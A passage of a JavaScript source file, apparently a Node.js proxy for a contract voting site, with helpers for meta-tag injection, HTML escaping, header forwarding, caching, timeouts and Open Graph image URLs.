  for (const key of tags.matchAll(/\b(?:property|name)=["']([^"']+)["']/gi)) {
    const attr = key[1].replace(/[.*+?^${}()|[\]\\]/g, "\\$&");
    const existing = new RegExp(`<meta\\s+[^>]*(?:property|name)=["']${attr}["'][^>]*>`, "i");
    if (existing.test(output)) {
      const removeTag = new RegExp(`\\s*<meta\\s+[^>]*(?:property|name)=["']${attr}["'][^>]*>`, "gi");
      output = output.replace(removeTag, "");
    }
  }
  return output.replace(/<head([^>]*)>/i, `<head$1>\n  ${tags.trim()}`);
}

function applyStandaloneModalCentering(html) {
  return html;
}

function promptFromShell(shellHTML) {
  return {
    title: shellHTML.match(/title:\s*'([^']*)'/)?.[1] || "",
    description: shellHTML.match(/description:\s*'([^']*)'/)?.[1] || "",
    cta: shellHTML.match(/cta:\s*'([^']*)'/)?.[1] || "",
  };
}

function escapeHTML(value) {
  return String(value)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function escapeAttribute(value) {
  return escapeHTML(value).replace(/"/g, "&quot;");
}

function cleanContextSlug(value) {
  const slug = String(value || "").trim().toLowerCase();
  if (!CONTEXT_SLUG_PATTERN.test(slug)) {
    return "";
  }
  return slug;
}

function renderURLTemplate(template, values) {
  return String(template || "").replace(/\{(customer|app|chain|contract_id|contract|id)\}/g, (_, key) => {
    return encodeURIComponent(values[key] || "");
  });
}

function isStandaloneHTMLEndpoint(pathname) {
  return pathname === "/api/standalone-html" || pathname === "/api/html" || pathname === "/api/render";
}

function isVotePath(pathname) {
  return Boolean(pageContextFromPath(pathname).contractId);
}

function hasContractQuery(incoming) {
  return (
    incoming.searchParams.has("contract_id") ||
    incoming.searchParams.has("contract") ||
    incoming.searchParams.has("id") ||
    incoming.searchParams.has("url")
  );
}

function isSocialCrawler(req) {
  const ua = String(req.headers["user-agent"] || "");
  return SOCIAL_CRAWLER_PATTERN.test(ua);
}

function shortContractId(contractId) {
  const clean = cleanContractId(contractId);
  if (!clean) {
    return "";
  }
  if (clean.length <= 14) {
    return clean;
  }
  return `${clean.slice(0, 6)}...${clean.slice(-6)}`;
}

function addDefaultListDomainParams(target, incoming) {
  const page = pageContextFromRequest(incoming);
  if (page.customer && !target.searchParams.has("customer")) {
    target.searchParams.set("customer", page.customer);
  }
  if (page.app && !target.searchParams.has("app")) {
    target.searchParams.set("app", page.app);
  }
  if (page.chain && !target.searchParams.has("chain")) {
    target.searchParams.set("chain", page.chain);
  }
  if (page.customer && page.app && !target.searchParams.has("collection")) {
    target.searchParams.set("collection", `${page.customer}.${page.app}`);
  }
}

function upstreamHeaders(req, overrides = {}) {
  const headers = new Headers();
  for (const [name, rawValue] of Object.entries(req.headers || {})) {
    const lower = name.toLowerCase();
    if (REQUEST_HEADER_BLOCKLIST.has(lower) || lower === "cookie") {
      continue;
    }
    if (rawValue === undefined) {
      continue;
    }
    headers.set(name, Array.isArray(rawValue) ? rawValue.join(", ") : String(rawValue));
  }

  for (const [name, value] of Object.entries(overrides)) {
    headers.set(name, value);
  }

  if (req.headers.host) {
    headers.set("x-forwarded-host", String(req.headers.host));
  }

  const bearer = String(process.env.BACKEND_BEARER_TOKEN || "").trim();
  if (bearer) {
    headers.set("authorization", `Bearer ${bearer}`);
  }

  return headers;
}

function backendHTMLHeaders(req) {
  return upstreamHeaders(req, {
    accept: "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
    "user-agent": process.env.BACKEND_HTML_USER_AGENT || "Twitterbot/1.0",
  });
}

function copyResponseHeaders(upstream, res, options = {}) {
  for (const [name, value] of upstream.headers.entries()) {
    const lower = name.toLowerCase();
    if (RESPONSE_HEADER_BLOCKLIST.has(lower)) {
      continue;
    }
    if (lower === "cache-control") {
      continue;
    }
    res.setHeader(name, value);
  }

  if (options.forceCache) {
    res.setHeader("Cache-Control", cacheControlForPath(options.requestPath || ""));
  } else {
    const upstreamCache = upstream.headers.get("cache-control");
    if (upstreamCache) {
      res.setHeader("Cache-Control", upstreamCache);
    }
  }

  const location = upstream.headers.get("location");
  if (location) {
    res.setHeader("Location", rewriteBackendLocation(location));
  }
}

async function pipeOrBuffer(upstream, res) {
  if (upstream.body && typeof Readable.fromWeb === "function") {
    return new Promise((resolve, reject) => {
      const stream = Readable.fromWeb(upstream.body);
      stream.on("error", reject);
      res.on("finish", resolve);
      stream.pipe(res);
    });
  }

  const body = Buffer.from(await upstream.arrayBuffer());
  return res.end(body);
}

async function fetchWithTimeout(url, init) {
  const controller = new AbortController();
  const timeout = setTimeout(() => controller.abort(), fetchTimeoutMS());
  try {
    return await fetch(url, {
      ...init,
      signal: controller.signal,
    });
  } finally {
    clearTimeout(timeout);
  }
}

async function readRequestBody(req) {
  const chunks = [];
  let total = 0;
  for await (const chunk of req) {
    total += chunk.length;
    if (total > MAX_REQUEST_BODY_BYTES) {
      throw new Error("Request body is too large");
    }
    chunks.push(chunk);
  }
  return Buffer.concat(chunks);
}

function incomingURL(req) {
  const host = req.headers.host || "localhost";
  const proto = req.headers["x-forwarded-proto"] || "https";
  return new URL(req.url || "/", `${proto}://${host}`);
}

function backendOrigin() {
  const raw = String(process.env.BACKEND_ORIGIN || DEFAULT_BACKEND_ORIGIN).trim();
  const parsed = new URL(raw);
  return new URL(parsed.origin);
}

function selfhostOrigin(incoming) {
  const raw = String(process.env.SELFHOST_ORIGIN || process.env.NEXT_SELFHOST_ORIGIN || DEFAULT_SELFHOST_ORIGIN).trim();
  if (!raw) {
    return "";
  }
  try {
    const parsed = new URL(raw);
    if (incoming && parsed.origin === incoming.origin) {
      return "";
    }
    return parsed.origin;
  } catch (_) {
    return "";
  }
}

function ogImageOrigin() {
  const raw = String(process.env.OG_IMAGE_ORIGIN || DEFAULT_OG_IMAGE_ORIGIN).trim();
  const parsed = new URL(raw);
  return new URL(parsed.origin);
}

function publicRequestURL(incoming) {
  const url = new URL(incoming.pathname + incoming.search, incoming.origin);
  url.searchParams.delete("json");
  return url.toString();
}

function publicOGImageURL(incoming, contractId) {
  const url = new URL("/api/og", selfhostOrigin(incoming) || ogImageOrigin().origin || incoming.origin);
  url.searchParams.set("ca", contractId);
  url.searchParams.set("v", "6");
  return url.toString();
}

function cacheControlForPath(pathname) {
  if (STATIC_ASSET_PATTERN.test(pathname)) {
    return process.env.STATIC_CACHE_CONTROL || DEFAULT_STATIC_CACHE_CONTROL;
  }
  return process.env.CACHE_CONTROL || DEFAULT_CACHE_CONTROL;
}

function fetchTimeoutMS() {
  const parsed = Number.parseInt(process.env.FETCH_TIMEOUT_MS || "", 10);
  if (Number.isFinite(parsed) && parsed > 0) {
    return parsed;
  }
  return DEFAULT_TIMEOUT_MS;
}

function rewriteBackendLocation(location) {
  try {
    const target = new URL(location, backendOrigin());
    if (target.origin !== backendOrigin().origin) {
      return location;
    }
    return target.pathname + target.search + target.hash;
  } catch (_) {
    return location;
  }
}

function setCommonHeaders(res) {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET, HEAD, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type, Authorization");
}

function sendJSON(res, statusCode, body, headers = {}) {
  for (const [name, value] of Object.entries(headers)) {
    res.setHeader(name, value);
  }
  res.statusCode = statusCode;
  res.setHeader("Content-Type", "application/json; charset=utf-8");
  return res.end(JSON.stringify(body));
}

function sendEmpty(res, statusCode) {
  res.statusCode = statusCode;
  return res.end();
}
